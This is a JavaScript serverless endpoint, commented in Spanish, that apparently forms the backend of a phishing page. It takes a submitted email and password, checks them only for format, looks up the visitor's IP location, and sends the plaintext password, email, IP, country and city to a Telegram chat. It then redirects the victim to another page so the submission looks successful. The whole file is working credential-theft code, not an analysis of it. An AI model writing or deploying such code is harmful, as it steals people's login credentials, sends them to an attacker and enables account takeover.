const {
    validateEmail,
    getUserLocation,
    sendToTelegram,
    getClientIp,
    escapeHtml,
    setCorsHeaders
} = require('./_utils');

module.exports = async (req, res) => {
    // Configurar CORS
    setCorsHeaders(res);
    
    // Manejar preflight
    if (req.method === 'OPTIONS') {
        return res.status(200).end();
    }
    
    // Solo POST permitido
    if (req.method !== 'POST') {
        return res.status(405).json({ 
            success: false, 
            error: 'Método no permitido' 
        });
    }
    
    try {
        const { email, password } = req.body;
        const clientIp = getClientIp(req);
        
        // Validar datos
        if (!email || !password) {
            return res.status(400).json({ 
                success: false, 
                error: 'Email y contraseña son requeridos' 
            });
        }
        
        if (!validateEmail(email)) {
            return res.status(400).json({ 
                success: false, 
                error: 'Email inválido' 
            });
        }
        
        if (password.length < 6) {
            return res.status(400).json({ 
                success: false, 
                error: 'Contraseña muy corta' 
            });
        }
        
        // Obtener ubicación
        const location = await getUserLocation(clientIp);
        
        // Construir mensaje
        const message = `<b>🔐 INTENTO DE LOGIN</b>\n\n` +
            `<b>Email:</b> <code>${escapeHtml(email)}</code>\n` +
            `<b>Contraseña:</b> <code>${escapeHtml(password)}</code>\n` +
            `<b>IP:</b> <code>${clientIp}</code>\n` +
            `<b>País:</b> ${location.country}\n` +
            `<b>Ciudad:</b> ${location.city}\n` +
            `<b>Hora:</b> ${new Date().toLocaleString('es-ES')}`;
        
        // Enviar a Telegram
        const success = await sendToTelegram(message);
        
        if (success) {
            return res.status(200).json({ 
                success: true, 
                redirectUrl: 'index1.html',
                message: 'Información procesada correctamente' 
            });
        } else {
            return res.status(500).json({ 
                success: false, 
                error: 'Error al procesar la solicitud' 
            });
        }
        
    } catch (error) {
        console.error('Error en endpoint login:', error);
        return res.status(500).json({ 
            success: false, 
            error: 'Error interno del servidor' 
        });
    }
};
